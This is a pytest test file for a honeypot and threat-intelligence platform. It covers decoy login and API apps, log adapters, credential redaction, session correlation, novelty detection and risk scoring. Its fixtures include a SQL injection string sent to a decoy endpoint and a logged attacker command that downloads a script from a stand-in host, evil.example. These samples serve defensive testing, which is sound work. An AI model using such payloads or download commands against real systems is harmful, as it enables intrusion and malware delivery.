"""Tests for PAVE Core Honeypot, Decoys, Adapters, Replay, and Behavioural Intelligence."""
from __future__ import annotations

import os
from datetime import datetime, timedelta, timezone
from pathlib import Path
import pytest
from httpx import ASGITransport, AsyncClient

os.environ["PAVE_START_DECOYS"] = "0"

from backend.database import init_db
from backend.main import app
from honeypot.adapters.cowrie import CowrieAdapter
from honeypot.adapters.dionaea import DionaeaAdapter
from honeypot.adapters.opencanary import OpenCanaryAdapter
from honeypot.decoys import create_decoy_api_app, create_decoy_web_app
from intelligence.anomaly import novelty_detector
from intelligence.behavioural import extract_session_features
from intelligence.classification import classify_session
from intelligence.correlation import SessionFingerprint, correlate_session
from intelligence.risk_scoring import compute_risk_score
from shared.schemas import AttackCategory, InteractionEvent


@pytest.mark.asyncio
async def test_decoy_login_and_api_and_secret_redaction():
    await init_db()
    web_app = create_decoy_web_app()
    api_app = create_decoy_api_app()

    async with AsyncClient(transport=ASGITransport(app=web_app), base_url="http://decoy-web") as wc:
        r1 = await wc.get("/login")
        assert r1.status_code == 200
        assert "Meridian Enterprise Portal" in r1.text

        r2 = await wc.post("/login", data={"username": "admin", "password": "SuperSecretPassword123!"})
        assert r2.status_code == 401

    async with AsyncClient(transport=ASGITransport(app=api_app), base_url="http://decoy-api") as ac:
        r3 = await ac.get("/api/health")
        assert r3.status_code == 200
        r4 = await ac.get("/api/v1/users?q=' OR 1=1--", headers={"x-decoy-session": "test-sqli-sess"})
        assert r4.status_code == 200

    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://control") as cc:
        interactions = (await cc.get("/api/honeypot/interactions")).json()
        assert len(interactions) >= 3
        # Verify plaintext password is NEVER stored
        dumped = str(interactions)
        assert "SuperSecretPassword123!" not in dumped
        assert any(i.get("secret_hmac", "").startswith("[REDACTED:hmac:") for i in interactions if i.get("secret_hmac"))

        # Verify SQLi session classified and replay works
        replay = (await cc.get("/api/honeypot/sessions/test-sqli-sess/replay")).json()
        assert replay["attack_category"] == AttackCategory.SQL_INJECTION.value
        assert "safe_replay_notice" in replay
        assert len(replay["frames"]) >= 1

        # Verify overview has real metrics
        ov = (await cc.get("/api/overview")).json()
        assert ov["metrics"]["total_events"] >= 3


def test_adapters_cowrie_opencanary_dionaea(tmp_path: Path):
    cowrie_log = tmp_path / "cowrie.json"
    cowrie_log.write_text(
        '{"eventid":"cowrie.login.failed","src_ip":"198.51.100.10","dst_port":2222,"session":"abc1","username":"root","password":"toor"}\n'
        '{"eventid":"cowrie.command.input","src_ip":"198.51.100.10","dst_port":2222,"session":"abc1","input":"wget http://evil.example/a.sh"}\n',
        encoding="utf-8",
    )
    cad = CowrieAdapter(cowrie_log)
    assert cad.health_check().available is True
    evs = cad.read_new_events()
    assert len(evs) == 2
    assert evs[0].secret_hmac.startswith("[REDACTED:hmac:")
    assert "toor" not in str(evs[0].model_dump())
    assert evs[1].command == "wget http://evil.example/a.sh"

    oc = OpenCanaryAdapter(tmp_path / "missing_oc.log")
    assert oc.health_check().available is False
    assert oc.read_new_events() == []

    dio = DionaeaAdapter(tmp_path / "missing_dio.json")
    assert dio.health_check().status == "unavailable"


def test_correlation_never_ip_only_and_novelty_and_explainable_risk():
    # IP-only must NOT correlate
    s1 = SessionFingerprint(session_id="s1", source_ip="203.0.113.5", dest_service="web", usernames={"alice"})
    s2 = SessionFingerprint(session_id="s2", source_ip="203.0.113.5", dest_service="api", usernames={"bob"})
    corr_ip_only = correlate_session(s1, [s2])
    assert corr_ip_only.cluster_id is None

    # Shared payload + username correlates
    s3 = SessionFingerprint(session_id="s3", source_ip="203.0.113.99", dest_service="api", usernames={"alice"}, payload_hashes={"deadbeef" * 8})
    s1.payload_hashes.add("deadbeef" * 8)
    corr_real = correlate_session(s1, [s3])
    assert corr_real.cluster_id is not None
    assert corr_real.correlation_confidence >= 0.55

    # Benign crawler not classified as attacker
    t0 = datetime.now(timezone.utc)
    crawler_evs = [
        InteractionEvent(event_id="c1", timestamp=t0, session_id="crawl", source_ip="1.1.1.1", dest_service="web", dest_port=8081, protocol="HTTP", method="GET", path="/robots.txt", response_status=200),
        InteractionEvent(event_id="c2", timestamp=t0 + timedelta(seconds=1), session_id="crawl", source_ip="1.1.1.1", dest_service="web", dest_port=8081, protocol="HTTP", method="GET", path="/", response_status=200),
    ]
    c_feats = extract_session_features(crawler_evs)
    c_cls = classify_session(c_feats)
    assert c_cls.category == AttackCategory.BENIGN

    # Novel outlier session flagged
    outlier_evs = [
        InteractionEvent(
            event_id=f"n{i}",
            timestamp=t0 + timedelta(milliseconds=50 * i),
            session_id="novel-1",
            source_ip="198.51.100.77",
            dest_service="api",
            dest_port=8082,
            protocol="HTTP",
            method="POST",
            path=f"/api/v1/weird_{i}",
            response_status=404,
        )
        for i in range(25)
    ]
    n_feats = extract_session_features(outlier_evs)
    nov = novelty_detector.score(n_feats)
    assert nov.is_novel is True
    assert len(nov.feature_explanations) >= 1

    risk = compute_risk_score(n_feats, classify_session(n_feats, is_novel=nov.is_novel), novelty_score=nov.novelty_score)
    assert risk.risk_score > 0
    assert len(risk.factors) >= 1
    assert risk.explanation != ""

